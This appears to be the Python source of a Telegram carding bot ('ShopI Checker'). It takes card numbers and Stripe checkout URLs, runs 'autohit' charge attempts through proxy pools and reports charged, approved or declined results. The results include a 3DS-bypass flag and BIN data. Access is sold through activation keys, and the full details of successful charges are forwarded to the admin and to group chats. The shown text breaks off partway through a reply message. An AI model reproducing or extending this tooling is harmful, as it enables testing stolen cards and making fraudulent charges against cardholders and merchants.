"""
ShopI Checker — Telegram Bot
Admin ID : 8233015284
Token    : TELEGRAM_BOT_TOKEN env var
"""

from __future__ import annotations

import asyncio
import html
import os
import sys
from datetime import datetime, timedelta
from pathlib import Path

from telegram import Update
from telegram.constants import ParseMode
from telegram.ext import Application, CommandHandler, ContextTypes

# ── Path setup ───────────────────────────────────────────────────────────────
sys.path.insert(0, str(Path(__file__).resolve().parent))

import database as db
from checker import bin_lookup, parse_co_card, run_hit_check, parse_proxy_format
from proxy_manager import check_proxy, check_proxies_bulk, format_bulk_results, format_bulk_results_html, country_flag, ms_bar

# ── Config ───────────────────────────────────────────────────────────────────
BOT_TOKEN        = os.environ["TELEGRAM_BOT_TOKEN"]
NOTIFY_BOT_TOKEN = os.environ.get("NOTIFY_BOT_TOKEN", "")
ADMIN_ID         = 8233015284
NOTIFY_CHAT_ID   = ADMIN_ID        # full private notify → admin
GROUP_CHAT_ID    = -1003917642749  # clean public notify → group 1
GROUP_CHAT_ID_2  = -1004347290990  # clean public notify → group 2

db.init_db()

# Premium emojis
BAMBOO = '<tg-emoji emoji-id="5465271641355350028">🎍</tg-emoji>'
ZANGI  = '<tg-emoji emoji-id="5226717982230591144">👨‍💻</tg-emoji>'

# Animated emoji pack — MovingIcons (@ShoutoEmoji)
def _e(eid: str, fallback: str) -> str:
    return f'<tg-emoji emoji-id="{eid}">{fallback}</tg-emoji>'

E_OK   = _e("5787428694322581130", "✅")   # check mark
E_X    = _e("5789885209457463202", "❌")   # cross mark
E_CARD = _e("5801180866071760635", "💳")   # credit card
E_WARN = _e("5800696552674561810", "⚠️")  # warning
E_WAIT = _e("5787432469598835099", "⏳")   # hourglass
E_SRCH = _e("5780522408385450404", "🔍")   # magnifying glass
E_STAT = _e("5787384838411522455", "📊")   # bar chart
E_CASH = _e("5787671690687286553", "💰")   # money bag
E_DOLR = _e("5803273988318695040", "💵")   # dollar bill
E_MNYS = _e("5787517290907962993", "💸")   # money with wings
E_CRWN = _e("5800664387664482264", "👑")   # crown
E_FIRE = _e("5805371392648023546", "🔥")   # fire
E_STAR = _e("5789410873269292841", "⭐")   # star
E_DIAM = _e("5801031740512275821", "💎")   # gem
E_TRGT = _e("5780530293945405228", "🎯")   # bullseye
E_ALRM = _e("5787488119490088755", "⏰")   # alarm clock
E_BELL = _e("5789387465697529488", "🔔")   # bell
E_ANON = _e("5789428375261023681", "📢")   # megaphone
E_SREN = _e("5805269760836899427", "🚨")   # siren
E_IDEA = _e("5778525162693463846", "💡")   # bulb
E_NOTE = _e("5801171696316583596", "📝")   # memo
E_GIFT = _e("5852779353330421386", "🎁")   # gift
E_PACK = _e("5854908544712707500", "📦")   # package
E_PRTY = _e("5789564388285354353", "🎉")   # party popper
E_GLOB = _e("5780471598922337683", "🌍")   # earth globe
E_LIKE = _e("5805609368195961657", "👍")   # thumbs up
E_BOOM = _e("5800856737774833096", "💥")   # explosion
E_HETR = _e("5789477419492576770", "❤️")  # heart
E_MGIC = _e("5780758335233986403", "🔮")   # crystal ball
E_PIN  = _e("5789626613771537810", "📌")   # pushpin
E_100  = _e("5800747065784929649", "💯")   # hundred
E_BATL = _e("5787570720301126508", "🔋")   # battery
E_RNBW = _e("5789588083619926822", "🌈")   # rainbow
E_GOLD = _e("5787555142454743098", "🥇")   # gold medal
E_SPRK = _e("5800848182199979489", "✨")   # sparkles
E_PHOR = _e("5789697042645258272", "📞")   # phone
E_PRAY = _e("5803030158730333625", "🙏")   # pray
E_RBBN = _e("5780759366026137680", "🎀")   # ribbon
E_MOON = _e("5780462553721212633", "🌙")   # moon
E_SUN  = _e("5780878882081083109", "☀️")  # sun
E_BOMB = _e("5780545356395711921", "💣")   # bomb
E_LOCK = _e("5789926376718995082", "🔓")   # unlock
E_CART = _e("5854965264050818921", "🛒")   # shopping cart
E_NEW  = _e("5854862833375776824", "🆕")   # new

# ═══════════════════════════════════════════════════════════════════════════════
#  CHARGE NOTIFY
# ═══════════════════════════════════════════════════════════════════════════════

async def send_charge_notify(
    card_str: str,
    username: str,
    uid: int,
    result: dict,
) -> None:
    """Send charge hit notifications: full details to admin, clean format to group."""
    if not NOTIFY_BOT_TOKEN:
        return
    try:
        from telegram import Bot as _Bot
        bot      = _Bot(NOTIFY_BOT_TOKEN)
        bin_info = result.get("bin_info") or {}
        elapsed  = result.get("seconds")
        t_str    = f"{elapsed:.2f}s" if elapsed is not None else "—"
        uname    = f"@{html.escape(username)}" if username else f"<code>{uid}</code>"

        # ── Full notify → admin (private) ─────────────────────────────────────
        admin_text = (
            f"{ZANGI} {fb('CHARGE HIT')} {E_OK}\n\n"
            f"<b>{E_CARD} Card    :</b> <code>{html.escape(card_str)}</code>\n"
            f"<b>{E_LIKE} User    :</b> {uname} (<code>{uid}</code>)\n"
            f"<b>💬 Message :</b> <code>{html.escape((result.get('result_msg') or '')[:100])}</code>\n\n"
            f"<b>━━━ 🏪 Merchant ━━━</b>\n"
            f"<b>🏬 Store   :</b> {html.escape(result.get('merchant') or 'Unknown')}\n"
            f"<b>{E_PACK} Product :</b> {html.escape(result.get('product') or 'Unknown')}\n"
            f"<b>{E_DOLR} Amount  :</b> {html.escape(result.get('price_display') or '-')}\n\n"
            f"<b>━━━ {E_CARD} BIN Info ━━━</b>\n"
            f"<b>{E_CASH} Bank    :</b> {html.escape(bin_info.get('bank') or 'Unknown')}\n"
            f"<b>{E_SPRK} Brand   :</b> {html.escape(bin_info.get('brand') or '?')} "
            f"{html.escape(bin_info.get('type') or '?')}\n"
            f"<b>{E_GLOB} Country :</b> {html.escape(bin_info.get('country') or 'Unknown')}\n"
            f"<b>⏱️ Time    :</b> {t_str}"
        )
        await bot.send_message(chat_id=NOTIFY_CHAT_ID, text=admin_text, parse_mode="HTML")

        # ── Clean notify → group via main bot (no CC) ────────────────────────
        group_text = (
            f"{E_OK} <b>Status:</b> CHARGED\n"
            f"📋 <b>Response:</b> {html.escape((result.get('result_msg') or 'Payment Successful')[:100])}\n"
            f"🏪 <b>Merchant:</b> {html.escape(result.get('merchant') or 'Unknown')}\n"
            f"{E_PACK} <b>Product:</b> {html.escape(result.get('product') or 'Unknown')}\n"
            f"{E_CASH} <b>Amount:</b> {html.escape(result.get('price_display') or '-')}\n"
            f"👨‍💻 <b>User:</b> {uname}"
        )
        main_bot = _Bot(BOT_TOKEN)
        await main_bot.send_message(chat_id=GROUP_CHAT_ID,   text=group_text,  parse_mode="HTML")
        await main_bot.send_message(chat_id=GROUP_CHAT_ID_2, text=admin_text,  parse_mode="HTML")

    except Exception:
        pass   # never crash the main flow


# ═══════════════════════════════════════════════════════════════════════════════
#  STYLING HELPERS
# ═══════════════════════════════════════════════════════════════════════════════

def esc(t: str) -> str:
    return html.escape(str(t or ""))


def fb(text: str) -> str:
    """Convert ASCII letters/digits to Unicode Mathematical Sans-Serif Bold."""
    out = []
    for ch in str(text):
        if 'A' <= ch <= 'Z':
            out.append(chr(0x1D5D4 + ord(ch) - ord('A')))
        elif 'a' <= ch <= 'z':
            out.append(chr(0x1D5EE + ord(ch) - ord('a')))
        elif '0' <= ch <= '9':
            out.append(chr(0x1D7EC + ord(ch) - ord('0')))
        else:
            out.append(ch)
    return ''.join(out)


def fbe(text) -> str:
    """Fancy-bold then HTML-escape — use for all dynamic values in responses."""
    return html.escape(fb(str(text or "")))


def days_left(expires_at: str | None) -> str:
    if not expires_at:
        return f"{E_100} Lifetime"
    try:
        delta = datetime.fromisoformat(expires_at) - datetime.utcnow()
        d, s = delta.days, delta.seconds
        if d < 0:
            return f"{E_WARN} <b>EXPIRED</b>"
        h = s // 3600
        return f"{d}d {h}h remaining"
    except Exception:
        return "?"


def status_badge(row) -> str:
    if not row["active"]:
        return f"{E_X} <b>INACTIVE</b>"
    try:
        if datetime.fromisoformat(row["expires_at"]) < datetime.utcnow():
            return f"{E_ALRM} <b>EXPIRED</b>"
    except (TypeError, ValueError):
        pass
    return f"{E_OK} <b>ACTIVE</b>"


def hit_header(status: str) -> str:
    if status == "charged":
        return f"{ZANGI} {fb('CHARGED')} {E_OK}"
    if status == "approved":
        return f"{ZANGI} {fb('APPROVED')} {E_FIRE}"
    return f"{ZANGI} {fb('DECLINED')} {E_X}"


# ═══════════════════════════════════════════════════════════════════════════════
#  AUTH GUARDS
# ═══════════════════════════════════════════════════════════════════════════════

def is_admin(uid: int) -> bool:
    return uid == ADMIN_ID


async def guard(update: Update) -> bool:
    """Returns True if user is allowed to proceed."""
    uid = update.effective_user.id
    if is_admin(uid):
        return True
    if not db.is_authorized(uid):
        await update.message.reply_html(
            f"{ZANGI} {fb('ACCESS DENIED')} {E_LOCK}\n\n"
            "You are <b>not authorized</b>.\n\n"
            "Use <code>/start &lt;KEY&gt;</code> to activate your account,\n"
            "or contact the administrator."
        )
        return False
    return True


# ═══════════════════════════════════════════════════════════════════════════════
#  USER COMMANDS
# ═══════════════════════════════════════════════════════════════════════════════

async def cmd_start(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    user = update.effective_user
    args = ctx.args

    if args:
        key_val = args[0].upper().strip()
        key = db.use_key(key_val, user.id)
        if not key:
            await update.message.reply_html(
                f"{ZANGI} {fb('INVALID KEY')} {E_X}\n\n"
                "Key is <b>invalid</b> or <b>already used</b>.\n"
                "Contact the admin to obtain a valid key."
            )
            return

        expires_at = db.upsert_user(
            user_id=user.id,
            username=user.username or "",
            first_name=user.first_name or "",
            days=key["days"],
            authorized_by=key["created_by"],
            key_used=key_val,
        )

        await update.message.reply_html(
            f"{ZANGI} {fb('ACTIVATED')} {E_OK}\n\n"
            f"<b>{E_PRTY} Welcome,</b> {esc(user.first_name)}!\n\n"
            f"<b>━━━ Account Details ━━━</b>\n"
            f"<b>{E_DIAM} Key Used :</b> <code>{esc(key_val)}</code>\n"
            f"<b>{E_WAIT} Duration :</b> {key['days']} days\n"
            f"<b>{E_ALRM} Expires  :</b> {days_left(expires_at)}\n\n"
            f"Use /cmds to see all available commands."
        )
        return

    if is_admin(user.id):
        await update.message.reply_html(
            f"{ZANGI} {fb('SHOPI BOT')} • {fb('Admin Panel')} {E_CRWN}\n\n"
            f"<b>Welcome back, Admin.</b>\n\n"
            f"<b>━━━ Quick Access ━━━</b>\n"
            f"/cmds — Full command reference\n"
            f"/users — View all users\n"
            f"/genkey — Generate an activation key\n"
            f"/auth — Manually authorize a user"
        )
    else:
        authorized = db.is_authorized(user.id)
        badge = f"{E_OK} You are <b>authorized</b>." if authorized else f"{E_X} You are <b>not authorized</b>."
        await update.message.reply_html(
            f"{ZANGI} {fb('SHOPI BOT')} {E_FIRE}\n\n"
            f"{badge}\n\n"
            f"Activate: <code>/start &lt;KEY&gt;</code>\n"
            f"Commands: /cmds"
        )


async def cmd_cmds(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    uid = update.effective_user.id

    admin_block = ""
    if is_admin(uid):
        admin_block = (
            f"\n◆ {E_CRWN} {fb('ADMIN COMMANDS')}\n"
            f"<code>{'─'*28}</code>\n"
            f"› <code>/auth</code>      {fb('uid days')}  ‣ {fb('Authorize user')}\n"
            f"› <code>/deauth</code>    {fb('uid')}       ‣ {fb('Revoke access')}\n"
            f"› <code>/adddays</code>   {fb('uid days')}  ‣ {fb('Extend access')}\n"
            f"› <code>/genkey</code>    {fb('days')}      ‣ {fb('Generate key')}\n"
            f"› <code>/genkeys</code>   {fb('amount days')} ‣ {fb('Generate mass keys')}\n"
            f"› <code>/delkey</code>    {fb('KEY')}       ‣ {fb('Delete unused key')}\n"
            f"› <code>/keys</code>               ‣ {fb('List all keys')}\n"
            f"› <code>/users</code>              ‣ {fb('List all users')}\n"
            f"› <code>/status</code>   {fb('uid')}        ‣ {fb('Full user report')}\n"
            f"› <code>/broadcast</code> {fb('msg')}       ‣ {fb('Message everyone')}\n"
        )

    text = (
        f"╭{'─'*26}╮\n"
        f"│  {BAMBOO}  {fb('TEAM BAMBOO BOT')}       │\n"
        f"╰{'─'*26}╯\n\n"
        f"◆ {E_CARD} {fb('CHECKER')}\n"
        f"<code>{'─'*28}</code>\n"
        f"› <code>/hit</code>\n"
        f"  ⌞ {fb('Single card Stripe autohit')}\n"
        f"  ⌞ <code>/hit &lt;url&gt; &lt;card&gt; [proxy]</code>\n\n"
        f"› <code>/mhit</code>\n"
        f"  ⌞ {fb('Mass cards — one URL, many cards')}\n"
        f"  ⌞ <code>/mhit &lt;url&gt; &lt;card1&gt; [card2...]</code>\n\n"
        f"› <code>/check</code>\n"
        f"  ⌞ {fb('BIN lookup only')}\n"
        f"  ⌞ <code>/check &lt;card&gt;</code>\n\n"
        f"◆ {E_MGIC} {fb('SETTINGS')}\n"
        f"<code>{'─'*28}</code>\n"
        f"› <code>/setproxy</code>    ‣ {fb('Save proxy (auto-checked)')}\n"
        f"› <code>/checkproxy</code>  ‣ {fb('Check proxies, mass support')}\n"
        f"› <code>/delproxy</code>    ‣ {fb('Remove saved proxy')}\n"
        f"› <code>/me</code>          ‣ {fb('Account info & stats')}\n"
        f"› <code>/start KEY</code>   ‣ {fb('Activate a key')}\n"
        f"{admin_block}\n"
        f"◆ {E_PIN} {fb('CARD FORMAT')}\n"
        f"<code>{'─'*28}</code>\n"
        f"<code>number|mm|yyyy|cvv</code>\n"
        f"  ⌞ {fb('e.g.')} <code>4111111111111111|12|2026|123</code>\n\n"
        f"◆ {E_GLOB} {fb('PROXY FORMATS')}\n"
        f"<code>{'─'*28}</code>\n"
        f"<code>host:port</code>\n"
        f"<code>host:port:user:pass</code>\n"
        f"<code>user:pass@host:port</code>\n\n"
        f"╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌╌\n"
        f"  {ZANGI} {fb('Developer Zangi')} • {BAMBOO} {fb('Team Bamboo')}"
    )

    anime_gif = "https://media.tenor.com/jOFn_8OhWrYAAAAC/anime-hacker.gif"
    try:
        await update.message.reply_animation(
            animation=anime_gif,
            caption=text,
            parse_mode=ParseMode.HTML,
        )
    except Exception:
        # Fallback — send as plain text if gif fails
        await update.message.reply_html(text)


async def cmd_me(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    if not await guard(update):
        return
    user = update.effective_user
    row = db.get_user(user.id)

    if is_admin(user.id) and not row:
        await update.message.reply_html(
            f"{ZANGI} {fb('ADMIN')} {E_CRWN}\n\n"
            f"<b>{E_PIN} ID    :</b> <code>{user.id}</code>\n"
            f"<b>{E_LIKE} Name  :</b> {esc(user.first_name)}\n"
            f"<b>{E_STAT} Role  :</b> {E_CRWN} <b>Administrator</b>\n"
            f"<b>♾️ Access :</b> Unlimited"
        )
        return

    if not row:
        await update.message.reply_html(f"{E_X} No account record found.")
        return

    total   = row["checks_done"] or 0
    charged = row["charged"]     or 0
    approved= row["approved"]    or 0
    declined= row["declined"]    or 0
    rate    = f"{charged/total*100:.1f}%" if total else "—"

    await update.message.reply_html(
        f"{ZANGI} {fb('MY ACCOUNT')} {E_LIKE}\n\n"
        f"<b>{E_PIN} User ID  :</b> <code>{user.id}</code>\n"
        f"<b>{E_LIKE} Name     :</b> {esc(user.first_name)}\n"
        f"<b>{E_STAR} Username :</b> @{esc(user.username or 'N/A')}\n\n"
        f"<b>━━━ {E_LOCK} Access ━━━</b>\n"
        f"<b>{E_STAT} Status   :</b> {status_badge(row)}\n"
        f"<b>{E_WAIT} Expires  :</b> {days_left(row['expires_at'])}\n"
        f"<b>{E_DIAM} Key      :</b> <code>{esc(row['key_used'] or 'Direct auth')}</code>\n\n"
        f"<b>━━━ {E_STAT} Statistics ━━━</b>\n"
        f"<b>{E_STAT} Total    :</b> {total}\n"
        f"<b>{E_CASH} Charged  :</b> {charged}\n"
        f"<b>{E_OK} Approved :</b> {approved}\n"
        f"<b>{E_X} Declined :</b> {declined}\n"
        f"<b>{E_STAT} Hit Rate :</b> {rate}\n\n"
        f"<b>{E_GLOB} Proxy    :</b> <code>{esc(row['proxy'] or 'Not set')}</code>"
    )


async def cmd_setproxy(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    if not await guard(update):
        return

    # Parse all proxies from the full message (supports spaces AND newlines)
    raw_text = update.message.text or ""
    parts = raw_text.split(None, 1)
    proxy_raw = parts[1] if len(parts) > 1 else ""
    proxies = [p.strip() for p in proxy_raw.split() if p.strip()]

    if not proxies:
        await update.message.reply_html(
            f"{E_X} <b>Usage:</b> <code>/setproxy &lt;proxy&gt;</code>\n\n"
            "<b>Accepted formats:</b>\n"
            "<code>host:port</code>\n"
            "<code>host:port:user:pass</code>\n"
            "<code>user:pass@host:port</code>\n\n"
            "<b>Mass save (one per line):</b>\n"
            "<code>/setproxy\nhost:port:user:pass\nhost:port:user:pass</code>\n\n"
            "<i>All live proxies are checked and saved automatically.</i>"
        )
        return

    uid = update.effective_user.id

    # ── Single proxy — detailed single-check flow ──────────────────────────────
    if len(proxies) == 1:
        proxy = proxies[0]
        wait_msg = await update.message.reply_html(
            f"{E_SRCH} <b>Checking proxy...</b>\n\n"
            f"<code>{esc(proxy)}</code>\n\n"
            f"<i>{E_WAIT} Testing connectivity, please wait...</i>"
        )
        try:
            result = await asyncio.to_thread(check_proxy, proxy)
        except Exception as exc:
            await wait_msg.edit_text(
                f"{E_X} <b>Proxy check error:</b> <code>{esc(str(exc)[:200])}</code>",
                parse_mode=ParseMode.HTML,
            )
            return

        if not result["alive"]:
            err = esc(result.get("error") or "No response")
            await wait_msg.edit_text(
                f"{ZANGI} {fb('PROXY REJECTED')} {E_X}\n\n"
                f"<b>{E_GLOB} Proxy  :</b> <code>{esc(proxy)}</code>\n"
                f"<b>{E_WARN} Reason :</b> {err}\n\n"
                f"<i>Proxy is dead — not saved. Fix it and try again.</i>",
                parse_mode=ParseMode.HTML,
            )
            return

        db.set_proxy(uid, proxy)
        flag = country_flag(result.get("country_code") or "")
        country = esc(result.get("country") or "Unknown")
        city = esc(result.get("city") or "")
        ms = result["ms"]
        bar = ms_bar(ms)
        loc = f"{flag} {country}" + (f", {city}" if city else "")
        await wait_msg.edit_text(
            f"{ZANGI} {fb('PROXY SAVED')} {E_OK}\n\n"
            f"<b>{E_GLOB} Proxy    :</b> <code>{esc(proxy)}</code>\n"
            f"<b>{E_STAT} Status   :</b> {E_OK} LIVE  {bar}\n"
            f"<b>{E_FIRE} Response :</b> {ms}ms\n"
            f"<b>{E_PIN} Location :</b> {loc}\n"
            + (f"<b>{E_PIN} Exit IP  :</b> <code>{esc(result['ip'])}</code>\n" if result.get("ip") else "")
            + (f"<b>{E_PHOR} ISP      :</b> {esc(result['isp'])}\n" if result.get("isp") else ""),
            parse_mode=ParseMode.HTML,
        )
        return

    # ── Mass proxies — bulk check, save all live ───────────────────────────────
    limit = 50
    if len(proxies) > limit:
        proxies = proxies[:limit]
        await update.message.reply_html(
            f"{E_WARN} <b>Limit: {limit} proxies.</b> First {limit} will be tested."
        )

    wait_msg = await update.message.reply_html(
        f"{ZANGI} {fb('PROXY CHECKER')} {E_GLOB}\n\n"
        f"{E_WAIT} <b>Checking {len(proxies)} proxies...</b>\n\n"
        f"<i>Testing all proxies, please wait...</i>"
    )

    try:
        results = await asyncio.to_thread(check_proxies_bulk, proxies)
    except Exception as exc:
        await wait_msg.edit_text(
            f"{E_X} <b>Check failed:</b> <code>{esc(str(exc)[:300])}</code>",
            parse_mode=ParseMode.HTML,
        )
        return

    live_results = [r for r in results if r["alive"]]
    dead_results = [r for r in results if not r["alive"]]

    if not live_results:
        await wait_msg.edit_text(
            f"{ZANGI} {fb('PROXY REJECTED')} {E_X}\n\n"
            f"{E_X} <b>All {len(proxies)} proxies are dead.</b>\n\n"
            f"<i>Nothing saved. Fix your proxies and try again.</i>",
            parse_mode=ParseMode.HTML,
        )
        return

    # Save all live proxies as a pool
    proxy_pool = "\n".join(r["proxy"] for r in live_results)
    db.set_proxy(uid, proxy_pool)

    count_live = len(live_results)
    count_dead = len(dead_results)
    saved_lines = "\n".join(
        f"  {E_OK} <code>{esc(r['proxy'])}</code>" for r in live_results[:10]
    )
    more = f"\n  <i>...and {count_live - 10} more</i>" if count_live > 10 else ""

    await wait_msg.edit_text(
        f"{ZANGI} {fb('PROXIES SAVED')} {E_OK}\n\n"
        f"{E_STAT} Tested: <b>{len(proxies)}</b>  |  "
        f"{E_OK} Live: <b>{count_live}</b>  |  "
        f"{E_X} Dead: <b>{count_dead}</b>\n\n"
        f"{E_OK} <b>Saved to your proxy pool:</b>\n"
        f"{saved_lines}{more}",
        parse_mode=ParseMode.HTML,
    )


async def cmd_delproxy(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    if not await guard(update):
        return
    db.set_proxy(update.effective_user.id, "")
    await update.message.reply_html(f"{E_OK} <b>Proxy removed successfully.</b>")


async def cmd_checkproxy(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    if not await guard(update):
        return

    # Collect proxies: split full message text (supports spaces AND newlines)
    raw_text = update.message.text or ""
    # Strip the command itself (/checkproxy or /checkproxy@botname)
    parts = raw_text.split(None, 1)
    proxy_raw = parts[1] if len(parts) > 1 else ""
    # Split on any whitespace (spaces, newlines, tabs)
    proxies = [p.strip() for p in proxy_raw.split() if p.strip()]

    if not proxies:
        await update.message.reply_html(
            f"{ZANGI} {fb('PROXY CHECKER')} {E_GLOB}\n\n"
            "<b>Usage:</b>\n"
            "<code>/checkproxy &lt;proxy1&gt; [proxy2] ...</code>\n\n"
            "<b>Mass check (one per line):</b>\n"
            "<code>/checkproxy\n"
            "host:port\n"
            "host:port:user:pass\n"
            "user:pass@host:port</code>\n\n"
            "<b>Supported formats:</b>\n"
            "• <code>host:port</code>\n"
            "• <code>host:port:user:pass</code>\n"
            "• <code>user:pass@host:port</code>\n\n"
            "<i>Dead proxies are listed but NOT saved to your account.\n"
            "Live proxies replace your saved proxy automatically.</i>"
        )
        return

    limit = 50
    if len(proxies) > limit:
        proxies = proxies[:limit]
        await update.message.reply_html(
            f"{E_WARN} <b>Limit: {limit} proxies per check.</b> First {limit} will be tested."
        )

    wait_msg = await update.message.reply_html(
        f"{ZANGI} {fb('PROXY CHECKER')} {E_GLOB}\n\n"
        f"{E_WAIT} <b>Checking {len(proxies)} {'proxy' if len(proxies)==1 else 'proxies'}...</b>\n\n"
        f"<i>This may take a moment. Please wait.</i>"
    )

    try:
        results = await asyncio.to_thread(check_proxies_bulk, proxies)
    except Exception as exc:
        await wait_msg.edit_text(
            f"{E_X} <b>Check failed:</b> <code>{esc(str(exc)[:300])}</code>",
            parse_mode=ParseMode.HTML,
        )
        return

    # Auto-save ALL live proxies to the user's account
    uid = update.effective_user.id
    live_results = [r for r in results if r["alive"]]
    if live_results:
        proxy_pool = "\n".join(r["proxy"] for r in live_results)
        db.set_proxy(uid, proxy_pool)

    # Build HTML result box with premium emojis
    _emap = {
        "GLOB": E_GLOB, "STAT": E_STAT, "OK": E_OK, "X": E_X,
        "FIRE": E_FIRE, "WARN": E_WARN, "PIN": E_PIN, "PHOR": E_PHOR,
        "CRWN": E_CRWN,
    }
    box_html = format_bulk_results_html(results, _emap, esc)

    footer = ""
    if live_results:
        count = len(live_results)
        saved_lines = "\n".join(
            f"<code>{esc(r['proxy'])}</code>" for r in live_results[:5]
        )
        more = f"\n<i>...and {count - 5} more</i>" if count > 5 else ""
        footer = (
            f"\n\n{E_OK} <b>{count} live {'proxy' if count == 1 else 'proxies'} saved!</b>\n"
            f"{saved_lines}{more}"
        )

    msg_text = box_html + footer
    # Telegram message limit is 4096 chars
    if len(msg_text) > 4000:
        msg_text = box_html[:3800] + "\n<i>... (truncated)</i>" + footer

    await wait_msg.edit_text(msg_text, parse_mode=ParseMode.HTML)


# ═══════════════════════════════════════════════════════════════════════════════
#  CHECKER COMMANDS
# ═══════════════════════════════════════════════════════════════════════════════

async def cmd_hit(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    if not await guard(update):
        return

    if len(ctx.args) < 2:
        await update.message.reply_html(
            f"{ZANGI} {fb('AUTO HITTER')} {E_FIRE}\n\n"
            "<b>Usage:</b>\n"
            "<code>/hit &lt;checkout_url&gt; &lt;card&gt; [proxy]</code>\n\n"
            "<b>Card format:</b>\n"
            "<code>number|mm|yyyy|cvv</code>\n\n"
            "<b>Example:</b>\n"
            "<code>/hit https://checkout.stripe.com/c/pay/... "
            "4111111111111111|12|2026|123</code>"
        )
        return

    checkout_url = ctx.args[0]
    card_str     = ctx.args[1]
    uid          = update.effective_user.id

    # Guard: user passed extra cards instead of a proxy
    if len(ctx.args) > 2 and "|" in ctx.args[2]:
        await update.message.reply_html(
            f"{E_X} <b>Multiple cards detected.</b>\n\n"
            "Use <code>/mhit</code> for mass checking:\n"
            "<code>/mhit &lt;url&gt; &lt;card1&gt; &lt;card2&gt; ...</code>"
        )
        return

    proxy_arg = ctx.args[2] if len(ctx.args) > 2 else None

    card = parse_co_card(card_str)
    if not card:
        await update.message.reply_html(
            f"{E_X} <b>Invalid card format.</b>\n"
            "Use: <code>number|mm|yyyy|cvv</code>"
        )
        return

    if proxy_arg:
        proxy_list_db = [proxy_arg]
    else:
        proxy_list_db = db.get_proxy_list(uid)
    proxy_str = proxy_list_db[0] if proxy_list_db else ""
    if not proxy_str:
        await update.message.reply_html(
            f"{E_X} <b>No proxy configured.</b>\n\n"
            "Set one with: <code>/setproxy host:port:user:pass</code>\n"
            "Or include inline: <code>/hit url card proxy</code>"
        )
        return

    pcount = len(proxy_list_db)
    proxy_label = f"{pcount} proxies" if pcount > 1 else "Configured"
    wait_msg = await update.message.reply_html(
        f"{BAMBOO} {fb('Team Bamboo')}\n\n"
        f"<b>{E_CARD} Card:</b> <code>{card['cc']}|{card['mm']}|{card['yy']}|{card['cvv']}</code>\n"
        f"<b>{E_GLOB} Proxy :</b> <code>{proxy_label}</code>\n"
        f"<b>{E_WAIT} Status:</b> Please wait..."
    )

    try:
        result = await asyncio.to_thread(
            run_hit_check,
            checkout_url,
            card_str,
            proxy_data=proxy_str,
            proxy_list=proxy_list_db,
            max_proxy_retries=max(2, pcount),
        )
    except Exception as exc:
        await wait_msg.edit_text(
            f"{E_X} <b>Internal error:</b>\n<code>{esc(str(exc)[:300])}</code>",
            parse_mode=ParseMode.HTML,
        )
        return

    if not result.get("ok"):
        err = esc(result.get("error", "Unknown error")[:300])
        dead = "⚰️ Session is dead." if result.get("session_dead") else ""
        await wait_msg.edit_text(
            f"{ZANGI} {fb('CHECK FAILED')} {E_X}\n\n"
            f"<b>{E_CARD} Card   :</b> <code>{esc(card_str)}</code>\n"
            f"<b>{E_WARN} Error  :</b> <code>{err}</code>\n"
            f"{dead}",
            parse_mode=ParseMode.HTML,
        )
        return

    db.update_stats(uid, result.get("result_status", "declined"))

    status    = result.get("result_status", "declined")
    if status == "charged":
        asyncio.create_task(send_charge_notify(
            card_str,
            update.effective_user.username or "",
            uid,
            result,
        ))
    bin_info  = result.get("bin_info") or {}
    elapsed   = result.get("seconds")
    time_str  = fb(f"{elapsed:.1f}s") if elapsed is not None else fb("N/A")
    tds_ok    = result.get("tds_bypassed", False)
    hcap      = f"{E_WARN} {fb('Yes')}" if result.get("hcaptcha") else fb("No")
    email_str = fbe(result.get("email") or "")

    # Status header line per result
    if status == "charged":
        status_line = f"{fb('CHARGED')} {E_OK} • {fb('Payment Successful')}"
        card_icon   = E_OK
    elif status == "approved":
        status_line = f"{fb('APPROVED')} 🟡 • {fb('Card Approved')}"
        card_icon   = "🟡"
    else:
        status_line = f"{fb('DECLINED')} {E_X} • {fb('Payment Failed')}"
        card_icon   = E_X

    tds_str = f"{E_OK} {fb('3DS Bypassed')}" if tds_ok else f"{E_X} {fb('3DS Not Bypassed')}"

    url_val = esc(
        result.get("success_url") or result.get("return_url") or
        result.get("redirect_url") or checkout_url
    )

    decline_msg = fbe((result.get("result_msg") or "Declined")[:120])

    if status == "declined":
        reply = (
            f"{ZANGI} {fb('DECLINED')} {E_X}\n\n"
            f"{E_CARD} <code>{esc(card_str)}</code>\n"
            f"{fb('━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━')}\n"
            f"{E_X} {fb('Status')}   : {fb('Payment Failed')}\n"
            f"{E_ALRM} {fb('Time')}     : {time_str} ↳ {tds_str}\n\n"
            f"{fb('━━━')} {E_CARD} {fb('BIN Info')} {fb('━━━')}\n"
            f"{E_CASH} {fb('Bank')}    : {fbe(bin_info.get('bank','Unknown'))}\n"
            f"{E_SPRK} {fb('Brand')}   : {fbe(bin_info.get('brand','?'))} "
            f"{fbe(bin_info.get('type','?'))} {fbe(bin_info.get('level','?'))}\n"
            f"{E_GLOB} {fb('Country')} : {fbe(bin_info.get('country','Unknown'))}\n\n"
            f"{fb('━━━')} {E_WARN} {fb('Decline Info')} {fb('━━━')}\n"
            f"{E_NOTE} {fb('Reason')}  : {decline_msg}\n"
            f"{E_SREN} {fb('hCaptcha')}: {hcap}\n\n"
            f"━ {ZANGI} {fb('Developer Zangi')}\n"
            f"━ {E_STAR} {fb('By')} @{esc(update.effective_user.username or str(uid))}"
        )
    else:
        reply = (
            f"{card_icon} <code>{esc(card_str)}</code>\n\n"
            f"{status_line}\n"
            f"{E_ALRM} {time_str} ↳ {tds_str}\n\n"
            f"{fb('━━━')} {E_CART} {fb('Merchant')} {fb('━━━')}\n"
            f"{E_GOLD} {fb('Store')}   : {fbe(result.get('merchant','Unknown'))}\n"
            f"{E_PACK} {fb('Product')} : {fbe(result.get('product','Unknown'))}\n"
            f"{E_DOLR} {fb('Amount')}  : {fbe(result.get('price_display','-'))}\n"
            f"📧 {fb('Email')}   : {email_str}\n"
            f"{E_PIN} {fb('Url')}: <code>{url_val}</code>\n\n"
            f"{fb('━━━')} {E_CARD} {fb('BIN Info')} {fb('━━━')}\n"
